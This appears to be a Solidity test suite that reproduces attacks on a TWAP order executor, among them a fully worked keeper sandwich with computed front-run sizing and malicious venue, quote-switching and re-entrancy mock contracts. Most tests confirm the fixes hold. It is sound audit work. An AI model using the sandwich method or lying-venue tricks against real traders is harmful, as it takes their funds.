// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {Math} from "@openzeppelin/contracts/utils/math/Math.sol";
import {ECDSA} from "@openzeppelin/contracts/utils/cryptography/ECDSA.sol";
import {MockERC20} from "../../src/mocks/MockERC20.sol";
import {PadFeeRouter} from "../../src/PadFeeRouter.sol";
import {UniTwapExecutor, ITwapFeeRouter, ITwapPermit2} from "../../src/twap/UniTwapExecutor.sol";

/// Adversarial repros for UniTwapExecutor against the REAL PadFeeRouter (30 bps app fee), deployed locally.
/// Each test is named EXPLOIT_ / SAFE_ / DESIGN_ for its verdict.

contract RPermit2 is ITwapPermit2 {
    mapping(address => mapping(address => mapping(address => uint256))) public allowance;
    function approve(address token, address spender, uint256 amount) external { allowance[msg.sender][token][spender] = amount; }
    function transferFrom(address from, address to, uint160 amount, address token) external {
        uint256 a = allowance[from][token][msg.sender];
        require(a >= amount, "permit2: allowance");
        allowance[from][token][msg.sender] = a - amount;
        IERC20(token).transferFrom(from, to, amount);
    }
}

/// Constant-product venue (no LP fee) shaped like PadV4Venue: buy() pulls quote from the caller; sellFor() only from the
/// fee router (which passes its caller as payer) or a self-paying trader (the attacker's direct leg).
contract AmmVenue {
    IERC20 public immutable q;
    IERC20 public immutable t;
    address public router;
    constructor(IERC20 q_, IERC20 t_) { q = q_; t = t_; }
    function setRouter(address r) external { router = r; }
    function quoteFor(address) external view returns (address) { return address(q); }
    function outGivenIn(uint256 a, uint256 rIn, uint256 rOut) public pure returns (uint256) { return (rOut * a) / (rIn + a); }
    function quoteBuy(uint256 qIn) external view returns (uint256) { return outGivenIn(qIn, q.balanceOf(address(this)), t.balanceOf(address(this))); }
    function buy(address, uint256 amountIn, uint256 minOut, address to, uint256) external returns (uint256 out) {
        out = outGivenIn(amountIn, q.balanceOf(address(this)), t.balanceOf(address(this)));
        q.transferFrom(msg.sender, address(this), amountIn);
        require(out >= minOut, "venue: minOut");
        t.transfer(to, out);
    }
    function sellFor(address, address payer, uint256 amountIn, uint256 minOut, address to, uint256) external returns (uint256 out) {
        require(msg.sender == router || payer == msg.sender, "venue: payer");
        out = outGivenIn(amountIn, t.balanceOf(address(this)), q.balanceOf(address(this)));
        t.transferFrom(payer, address(this), amountIn);
        require(out >= minOut, "venue: minOut");
        q.transfer(to, out);
    }
}

/// A venue a maker was tricked into signing: buy() takes the quote, reports a huge amount, delivers nothing.
contract EvilBuyVenue {
    address public immutable q;
    constructor(address q_) { q = q_; }
    function quoteFor(address) external view returns (address) { return q; }
    function buy(address, uint256 amountIn, uint256, address, uint256) external returns (uint256) {
        IERC20(q).transferFrom(msg.sender, address(this), amountIn);
        return type(uint128).max; // lies; the router never measures what `to` got
    }
}

/// quoteFor answers by caller: the real quote to the executor's _check, a junk token to the router.
contract SwitchVenue {
    address public immutable q;
    MockERC20 public immutable junk;
    address public immutable router;
    constructor(address q_, address router_) { q = q_; router = router_; junk = new MockERC20("JUNK", "JUNK", 6, 0); }
    function quoteFor(address) external view returns (address) { return msg.sender == router ? address(junk) : q; }
    function sellFor(address token, address payer, uint256 amountIn, uint256, address to, uint256) external returns (uint256) {
        IERC20(token).transferFrom(payer, address(this), amountIn); // the maker's tokens: kept
        junk.mint(to, 1e30); // "proceeds" in a worthless token clear any min-out
        return 1e30;
    }
}

/// A venue that pays a fixed price, out of its own float, in whatever quote it is told.
contract FixedVenue {
    address public immutable q;
    uint256 public immutable pricePer1e18; // quote raw per 1e18 token raw
    constructor(address q_, uint256 p) { q = q_; pricePer1e18 = p; }
    function quoteFor(address) external view returns (address) { return q; }
    function sellFor(address token, address payer, uint256 amountIn, uint256, address to, uint256) external returns (uint256 out) {
        IERC20(token).transferFrom(payer, address(this), amountIn);
        out = (amountIn * pricePer1e18) / 1e18;
        if (out == 0) out = 1;
        IERC20(q).transfer(to, out);
    }
}

/// 1% burned on every transfer (fee-on-transfer).
contract FotToken is ERC20 {
    constructor() ERC20("FOT", "FOT") {}
    function decimals() public pure override returns (uint8) { return 6; }
    function mint(address to, uint256 a) external { _mint(to, a); }
    function _update(address from, address to, uint256 v) internal override {
        if (from != address(0) && to != address(0)) {
            uint256 burn = v / 100;
            super._update(from, address(0), burn);
            v -= burn;
        }
        super._update(from, to, v);
    }
}

/// A token whose transfer calls back into the executor (re-entrancy probe).
contract HookToken is ERC20 {
    address public target;
    bytes public data;
    constructor() ERC20("HOOK", "HOOK") {}
    function mint(address to, uint256 a) external { _mint(to, a); }
    function arm(address t, bytes calldata d) external { target = t; data = d; }
    function _update(address from, address to, uint256 v) internal override {
        super._update(from, to, v);
        if (target != address(0) && from != address(0)) {
            address t = target;
            target = address(0);
            (bool ok, bytes memory r) = t.call(data);
            if (!ok) assembly { revert(add(r, 32), mload(r)) }
        }
    }
}

/// ERC-1271 smart-wallet maker owned by one EOA key.
contract Wallet1271 {
    address public immutable owner;
    constructor(address o) { owner = o; }
    function isValidSignature(bytes32 h, bytes calldata sig) external view returns (bytes4) {
        (address r,,) = ECDSA.tryRecover(h, sig);
        return r == owner ? bytes4(0x1626ba7e) : bytes4(0xffffffff);
    }
    function exec(address to, bytes calldata d) external { require(msg.sender == owner); (bool ok,) = to.call(d); require(ok); }
}

contract UniTwapReproTest is Test {
    MockERC20 usdc;
    MockERC20 tok;
    RPermit2 p2;
    PadFeeRouter router;
    AmmVenue venue;
    UniTwapExecutor ex;
    uint256 makerKey = 0xA11CE;
    address maker;
    uint256 attackerKey = 0xBAD;
    address attacker;
    address keeper = address(0xBEEF);
    address feeTo = address(0xFEE);

    function setUp() public {
        vm.warp(1_000_000);
        usdc = new MockERC20("USDC", "USDC", 6, 0);
        tok = new MockERC20("TOK", "TOK", 18, 0);
        p2 = new RPermit2();
        router = new PadFeeRouter(feeTo, 30);
        venue = new AmmVenue(usdc, tok);
        venue.setRouter(address(router));
        usdc.mint(address(venue), 1_000_000e6); // 1M USDC : 1M TOK, spot 1.00
        tok.mint(address(venue), 1_000_000e18);
        ex = new UniTwapExecutor(ITwapFeeRouter(address(router)), ITwapPermit2(address(p2)));
        maker = vm.addr(makerKey);
        attacker = vm.addr(attackerKey);
        _fund(maker, 100_000e6, 100_000e18, ex);
    }

    function _fund(address who, uint256 u, uint256 t, UniTwapExecutor e) internal {
        usdc.mint(who, u);
        tok.mint(who, t);
        vm.startPrank(who);
        usdc.approve(address(p2), type(uint256).max);
        tok.approve(address(p2), type(uint256).max);
        p2.approve(address(usdc), address(e), type(uint160).max);
        p2.approve(address(tok), address(e), type(uint160).max);
        vm.stopPrank();
    }

    function _order(bool sell, uint256 total, uint32 slices, uint256 limit, uint256 nonce) internal view returns (UniTwapExecutor.TwapOrder memory) {
        return UniTwapExecutor.TwapOrder({
            maker: maker, token: address(tok), quote: address(usdc), venue: address(venue), sell: sell, totalIn: total,
            slices: slices, interval: 600, start: uint64(block.timestamp), deadline: uint64(block.timestamp + 3_600),
            limitPrice: limit, keeperFeeBps: 10, nonce: nonce
        });
    }

    function _sign(uint256 key, UniTwapExecutor e, UniTwapExecutor.TwapOrder memory o) internal view returns (bytes memory) {
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(key, e.hashOrder(o));
        return abi.encodePacked(r, s, v);
    }

    // ───────────────────────── 1. keeper sandwich inside the limit ─────────────────────────

    /// Maker buys 10,000 USDC of TOK in one slice with a limit 5% above spot (1.05 USDC/TOK, all fees included).
    /// The keeper front-runs to push the price to exactly where the slice lands AT the limit, fills, back-runs.
    function test_DESIGN_1_keeper_sandwich_extracts_the_whole_limit_slack() public {
        uint256 A = 10_000e6;
        UniTwapExecutor.TwapOrder memory o = _order(false, A, 1, 1.05e24, 1); // 1.05e6 quote raw per 1e18 tok -> per 1e36: 1.05e24
        bytes memory sig = _sign(makerKey, ex, o);

        uint256 n = A - (A * 10) / 10_000; // after the keeper fee
        uint256 n2 = n - (n * 30) / 10_000; // after the router's app fee: what hits the pool
        uint256 honestOut = venue.quoteBuy(n2);
        uint256 m = Math.mulDiv(A, 1e36, o.limitPrice, Math.Rounding.Ceil); // the executor's minOut

        // front-run size: pool quote reserve X' with k*n2 / (X'(X'+n2)) == m  ->  X' = (sqrt(n2^2 + 4 k n2 / m) - n2) / 2
        uint256 X = usdc.balanceOf(address(venue));
        uint256 k = X * tok.balanceOf(address(venue));
        uint256 Xp = (Math.sqrt(n2 * n2 + Math.mulDiv(4 * k, n2, m)) - n2) / 2;
        uint256 a = ((Xp - X) * 9_995) / 10_000; // a hair inside, for rounding

        usdc.mint(attacker, a);
        uint256 atk0 = usdc.balanceOf(attacker);
        vm.startPrank(attacker);
        usdc.approve(address(venue), type(uint256).max);
        tok.approve(address(venue), type(uint256).max);
        uint256 got = venue.buy(address(tok), a, 0, attacker, 0); // front-run
        vm.stopPrank();

        uint256 mk0 = tok.balanceOf(maker);
        vm.warp(o.start + 599); // keeper picks any second in the 600 s window
        vm.prank(attacker); // the keeper IS the attacker; it also pockets the keeper fee
        ex.executeSlice(o, sig, 0);
        uint256 makerOut = tok.balanceOf(maker) - mk0;

        vm.prank(attacker);
        venue.sellFor(address(tok), attacker, got, 0, attacker, 0); // back-run
        uint256 profit = usdc.balanceOf(attacker) - atk0;

        emit log_named_uint("honest fill, TOK wei", honestOut);
        emit log_named_uint("sandwiched fill, TOK wei", makerOut);
        emit log_named_uint("limit minOut, TOK wei", m);
        emit log_named_uint("attacker front-run size, USDC raw", a);
        emit log_named_uint("attacker profit incl keeper fee, USDC raw", profit);
        emit log_named_uint("maker loss vs honest fill, bps", ((honestOut - makerOut) * 10_000) / honestOut);
        assertGe(makerOut, m, "the limit itself held");
        assertLt(makerOut, (honestOut * 97) / 100, "maker lost >3% vs an honest fill");
        assertGt(profit, 300e6, "attacker nets >300 USDC on a 10,000 USDC slice");
    }

    /// At t == start + (i+1)*interval BOTH slice i and slice i+1 are inside their windows: two slices in one block,
    /// one sandwich. The NatSpec says a late keeper "can never bunch slices".
    /// FIXED (was EXPLOIT 6): windows are half-open, so the boundary second belongs to slice i+1 only.
    function test_FIXED_6_boundary_second_runs_one_slice_only() public {
        UniTwapExecutor.TwapOrder memory o = _order(false, 3_000e6, 3, 2e24, 1);
        bytes memory sig = _sign(makerKey, ex, o);
        vm.warp(o.start + o.interval); // the shared boundary second
        vm.expectRevert(UniTwapExecutor.Missed.selector);
        ex.executeSlice(o, sig, 0);
        ex.skipMissed(o, 0);
        ex.executeSlice(o, sig, 1);
        vm.expectRevert(UniTwapExecutor.TooEarly.selector);
        ex.executeSlice(o, sig, 2);
        assertEq(ex.filled(ex.hashOrder(o)), 2, "one fill at this timestamp (plus the recorded miss)");
    }

    // ───────────────────────── 2. Permit2 allowance after cancel / fill ─────────────────────────

    function test_SAFE_2_cancelled_filled_forged_and_rerouted_orders_cannot_pull() public {
        UniTwapExecutor.TwapOrder memory o = _order(false, 300e6, 1, 2e24, 1);
        bytes memory sig = _sign(makerKey, ex, o);
        ex.executeSlice(o, sig, 0);
        vm.expectRevert(UniTwapExecutor.WrongSlice.selector);
        ex.executeSlice(o, sig, 0); // finished
        vm.expectRevert(UniTwapExecutor.WrongSlice.selector);
        ex.executeSlice(o, sig, 1); // past the end

        UniTwapExecutor.TwapOrder memory c = _order(false, 300e6, 1, 2e24, 2);
        bytes memory csig = _sign(makerKey, ex, c);
        vm.prank(maker);
        ex.cancel(c);
        vm.expectRevert(UniTwapExecutor.OrderCancelledOrVoid.selector);
        ex.executeSlice(c, csig, 0);

        // forged: maker = victim, signed by the attacker
        UniTwapExecutor.TwapOrder memory f = _order(false, 50_000e6, 1, type(uint128).max, 3);
        bytes memory fsig = _sign(attackerKey, ex, f);
        vm.expectRevert(UniTwapExecutor.BadSignature.selector);
        ex.executeSlice(f, fsig, 0);

        // keeper swaps venue or token on a genuine signature
        UniTwapExecutor.TwapOrder memory g = _order(true, 300e18, 1, 1, 4);
        bytes memory gsig = _sign(makerKey, ex, g);
        FixedVenue other = new FixedVenue(address(usdc), 1);
        g.venue = address(other);
        vm.expectRevert(UniTwapExecutor.BadSignature.selector);
        ex.executeSlice(g, gsig, 0);
        g.venue = address(venue);
        g.token = address(usdc);
        vm.expectRevert(); // WrongQuote / BadSignature: never a pull
        ex.executeSlice(g, gsig, 0);
    }

    /// The allowance is per (maker, token, executor), not per order: cancelling order A leaves any OTHER order the maker
    /// ever signed able to spend it. Only invalidateNonces (or revoking on Permit2) kills them all.
    function test_DESIGN_2_cancel_one_order_old_sibling_still_spends_allowance() public {
        UniTwapExecutor.TwapOrder memory oldB = _order(false, 5_000e6, 1, 2e24, 7); // signed "long ago"
        bytes memory bsig = _sign(makerKey, ex, oldB);
        UniTwapExecutor.TwapOrder memory a = _order(false, 300e6, 1, 2e24, 8);
        vm.prank(maker);
        ex.cancel(a);
        uint256 u0 = usdc.balanceOf(maker);
        ex.executeSlice(oldB, bsig, 0);
        assertEq(u0 - usdc.balanceOf(maker), 5_000e6, "the sibling pulled");

        UniTwapExecutor.TwapOrder memory oldC = _order(false, 5_000e6, 1, 2e24, 6);
        bytes memory csig2 = _sign(makerKey, ex, oldC);
        vm.prank(maker);
        ex.invalidateNonces(9);
        vm.expectRevert(UniTwapExecutor.OrderCancelledOrVoid.selector);
        ex.executeSlice(oldC, csig2, 0);
    }

    // ───────────────────────── 3. replay ─────────────────────────

    function test_SAFE_3_no_replay_across_chain_or_executor() public {
        UniTwapExecutor.TwapOrder memory o = _order(false, 300e6, 1, 2e24, 1);
        bytes memory sig = _sign(makerKey, ex, o);
        UniTwapExecutor ex2 = new UniTwapExecutor(ITwapFeeRouter(address(router)), ITwapPermit2(address(p2)));
        _fund(maker, 0, 0, ex2);
        vm.expectRevert(UniTwapExecutor.BadSignature.selector);
        ex2.executeSlice(o, sig, 0);
        ex.executeSlice(o, sig, 0); // original domain works
        UniTwapExecutor.TwapOrder memory o2 = _order(false, 300e6, 1, 2e24, 2);
        bytes memory sig2 = _sign(makerKey, ex, o2);
        vm.chainId(block.chainid + 1);
        vm.expectRevert(UniTwapExecutor.BadSignature.selector);
        ex.executeSlice(o2, sig2, 0);
    }

    // ───────────────────────── 4. fee-on-transfer / stranded balances ─────────────────────────

    /// FoT quote on a BUY: fails closed (the taxed pull leaves too little to fund net + fee) -> no loss.
    function test_SAFE_4a_fot_quote_buy_fails_closed() public {
        FotToken fot = new FotToken();
        FixedVenue v = new FixedVenue(address(fot), 1e6);
        fot.mint(maker, 1_000e6);
        vm.startPrank(maker);
        fot.approve(address(p2), type(uint256).max);
        p2.approve(address(fot), address(ex), type(uint160).max);
        vm.stopPrank();
        UniTwapExecutor.TwapOrder memory o = _order(false, 300e6, 1, 2e24, 1);
        o.quote = address(fot);
        o.venue = address(v);
        bytes memory sig = _sign(makerKey, ex, o);
        vm.expectRevert();
        ex.executeSlice(o, sig, 0);
        assertEq(fot.balanceOf(maker), 1_000e6, "nothing moved");
    }

    /// FIXED (was DESIGN 4c): FoT quote on a SELL - the executor measures what reaches the maker and refuses under the limit.
    function test_FIXED_4c_fot_quote_sell_refused_below_limit() public {
        FotToken fot = new FotToken();
        FixedVenue v = new FixedVenue(address(fot), 1e6); // 1.00 per TOK
        fot.mint(address(v), 1_000_000e6);
        UniTwapExecutor.TwapOrder memory o = _order(true, 100e18, 1, 0.98e24, 1); // sell at >= 0.98 after all fees
        o.quote = address(fot);
        o.venue = address(v);
        o.keeperFeeBps = 0;
        bytes memory sig = _sign(makerKey, ex, o);
        uint256 t0 = tok.balanceOf(maker);
        vm.expectRevert(UniTwapExecutor.LimitNotMet.selector);
        ex.executeSlice(o, sig, 0);
        assertEq(tok.balanceOf(maker), t0, "nothing sold");
    }

    /// The sell path refunds `left = token.balanceOf(this)`, the executor's WHOLE balance, not this slice's remainder.
    /// Any token stranded in the executor (mis-send, FoT residue, a SwitchVenue payout) is swept by anyone who signs a
    /// 1-wei sell order of that token through a venue they control.
    /// FIXED (was EXPLOIT 4b): refunds are this slice's balance delta only; stranded tokens are never paid out.
    function test_FIXED_4b_stranded_tokens_cannot_be_swept() public {
        tok.mint(address(ex), 500e18); // stranded (e.g. a user sent tokens to the "TWAP contract")
        FixedVenue v = new FixedVenue(address(usdc), 1);
        usdc.mint(address(v), 10);
        _fund(attacker, 0, 1, ex);
        UniTwapExecutor.TwapOrder memory o = UniTwapExecutor.TwapOrder({
            maker: attacker, token: address(tok), quote: address(usdc), venue: address(v), sell: true, totalIn: 1,
            slices: 1, interval: 600, start: uint64(block.timestamp), deadline: uint64(block.timestamp + 600),
            limitPrice: 1, keeperFeeBps: 0, nonce: 1
        });
        bytes memory sig = _sign(attackerKey, ex, o);
        vm.prank(attacker);
        ex.executeSlice(o, sig, 0);
        assertEq(tok.balanceOf(attacker), 0, "the attacker swept nothing");
        assertEq(tok.balanceOf(address(ex)), 500e18, "the stranded balance stayed put");
    }

    // ───────────────────────── 5. lying venue ─────────────────────────

    /// BUY through a venue that takes the quote and delivers nothing: the real router trusts the venue to enforce min-out,
    /// and the executor never measures the maker's token balance. The slice is lost, no revert.
    /// FIXED (was EXPLOIT 5a): the executor measures the maker's token receipt; a venue that delivers less reverts.
    function test_FIXED_5a_evil_buy_venue_reverts() public {
        EvilBuyVenue v = new EvilBuyVenue(address(usdc));
        UniTwapExecutor.TwapOrder memory o = _order(false, 3_000e6, 3, 1.05e24, 1);
        o.venue = address(v);
        bytes memory sig = _sign(makerKey, ex, o);
        uint256 u0 = usdc.balanceOf(maker);
        uint256 t0 = tok.balanceOf(maker);
        vm.expectRevert(UniTwapExecutor.LimitNotMet.selector);
        ex.executeSlice(o, sig, 0);
        assertEq(usdc.balanceOf(maker), u0, "nothing paid");
        assertEq(tok.balanceOf(maker), t0);
    }

    /// SELL through a venue whose quoteFor answers the executor with USDC but the router with a junk token: the router
    /// measures and min-out-checks JUNK, the executor measures USDC got = 0 and pays the maker 0. The maker's tokens are gone.
    /// FIXED (was EXPLOIT 5b): the executor checks measured proceeds in the SIGNED quote; a quote-switching venue reverts.
    function test_FIXED_5b_quote_switching_venue_sell_reverts() public {
        SwitchVenue v = new SwitchVenue(address(usdc), address(router));
        UniTwapExecutor.TwapOrder memory o = _order(true, 300e18, 3, 0.9e24, 1);
        o.venue = address(v);
        bytes memory sig = _sign(makerKey, ex, o);
        uint256 u0 = usdc.balanceOf(maker);
        uint256 t0 = tok.balanceOf(maker);
        vm.expectRevert(UniTwapExecutor.LimitNotMet.selector);
        ex.executeSlice(o, sig, 0);
        assertEq(tok.balanceOf(maker), t0, "nothing sold");
        assertEq(usdc.balanceOf(maker), u0);
    }

    /// SELL through a venue that pays nothing: the router MEASURES proceeds and reverts. The sell path is router-guarded.
    function test_SAFE_5c_sell_venue_that_underpays_is_caught_by_router() public {
        FixedVenue v = new FixedVenue(address(usdc), 1); // ~0 per TOK
        usdc.mint(address(v), 1e6);
        UniTwapExecutor.TwapOrder memory o = _order(true, 300e18, 3, 0.9e24, 1);
        o.venue = address(v);
        bytes memory sig = _sign(makerKey, ex, o);
        vm.expectRevert(PadFeeRouter.Slippage.selector);
        ex.executeSlice(o, sig, 0);
    }

    // ───────────────────────── misc ─────────────────────────

    function test_SAFE_7_high_s_malleated_signature_rejected() public {
        UniTwapExecutor.TwapOrder memory o = _order(false, 300e6, 1, 2e24, 1);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(makerKey, ex.hashOrder(o));
        uint256 N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
        bytes memory mal = abi.encodePacked(r, bytes32(N - uint256(s)), v == 27 ? uint8(28) : uint8(27));
        vm.expectRevert(UniTwapExecutor.BadSignature.selector);
        ex.executeSlice(o, mal, 0);
    }

    function test_SAFE_7b_erc1271_maker_works_and_is_bound_to_its_address() public {
        Wallet1271 w1 = new Wallet1271(maker);
        Wallet1271 w2 = new Wallet1271(maker);
        usdc.mint(address(w1), 1_000e6);
        usdc.mint(address(w2), 1_000e6);
        vm.startPrank(maker);
        w1.exec(address(usdc), abi.encodeCall(IERC20.approve, (address(p2), type(uint256).max)));
        w1.exec(address(p2), abi.encodeCall(RPermit2.approve, (address(usdc), address(ex), type(uint160).max)));
        w2.exec(address(usdc), abi.encodeCall(IERC20.approve, (address(p2), type(uint256).max)));
        w2.exec(address(p2), abi.encodeCall(RPermit2.approve, (address(usdc), address(ex), type(uint160).max)));
        vm.stopPrank();
        UniTwapExecutor.TwapOrder memory o = _order(false, 300e6, 1, 2e24, 1);
        o.maker = address(w1);
        bytes memory sig = _sign(makerKey, ex, o);
        o.maker = address(w2); // same owner key, other wallet
        vm.expectRevert(UniTwapExecutor.BadSignature.selector);
        ex.executeSlice(o, sig, 0);
        o.maker = address(w1);
        ex.executeSlice(o, sig, 0);
        assertEq(usdc.balanceOf(address(w1)), 700e6);
    }

    function test_SAFE_8_skipMissed_cannot_skip_a_live_slice_and_deadline_edges() public {
        UniTwapExecutor.TwapOrder memory o = _order(false, 3_000e6, 3, 2e24, 1);
        o.deadline = uint64(o.start + 900); // mid slice 1's window
        bytes memory sig = _sign(makerKey, ex, o);
        vm.warp(o.start + o.interval - 1); // last second of slice 0's (half-open) window
        vm.expectRevert(UniTwapExecutor.NotMissed.selector);
        ex.skipMissed(o, 0);
        vm.warp(o.start + o.interval);
        ex.skipMissed(o, 0); // now genuinely missed
        vm.expectRevert(UniTwapExecutor.NotMissed.selector);
        ex.skipMissed(o, 1);
        vm.warp(o.start + 901);
        vm.expectRevert(UniTwapExecutor.Expired.selector);
        ex.executeSlice(o, sig, 1);
    }

    function test_SAFE_9_remainder_exact_and_no_approvals_or_balances_left() public {
        UniTwapExecutor.TwapOrder memory o = _order(false, 3_000e6 + 2, 3, 2e24, 1);
        bytes memory sig = _sign(makerKey, ex, o);
        uint256 u0 = usdc.balanceOf(maker);
        for (uint32 i = 0; i < 3; i++) {
            vm.warp(o.start + uint256(i) * o.interval + 1);
            ex.executeSlice(o, sig, i);
        }
        assertEq(u0 - usdc.balanceOf(maker), 3_000e6 + 2);
        UniTwapExecutor.TwapOrder memory s = _order(true, 30e18, 1, 0.5e24, 2);
        s.start = uint64(o.start + 2 * uint256(o.interval)); // via_ir caches block.timestamp across vm.warp
        ex.executeSlice(s, _sign(makerKey, ex, s), 0);
        assertEq(usdc.allowance(address(ex), address(router)), 0);
        assertEq(tok.allowance(address(ex), address(venue)), 0);
        assertEq(usdc.balanceOf(address(ex)), 0);
        assertEq(tok.balanceOf(address(ex)), 0);
    }

    function test_SAFE_10_token_callback_reentry_blocked() public {
        HookToken h = new HookToken();
        h.mint(maker, 1_000e18);
        vm.startPrank(maker);
        h.approve(address(p2), type(uint256).max);
        p2.approve(address(h), address(ex), type(uint160).max);
        vm.stopPrank();
        FixedVenue v = new FixedVenue(address(usdc), 1e6);
        usdc.mint(address(v), 1_000e6);
        UniTwapExecutor.TwapOrder memory o = _order(true, 300e18, 3, 0.5e24, 1);
        o.token = address(h);
        o.venue = address(v);
        bytes memory sig = _sign(makerKey, ex, o);
        h.arm(address(ex), abi.encodeCall(UniTwapExecutor.executeSlice, (o, sig, 0)));
        vm.expectRevert(bytes4(keccak256("ReentrancyGuardReentrantCall()")));
        ex.executeSlice(o, sig, 0);
    }
}
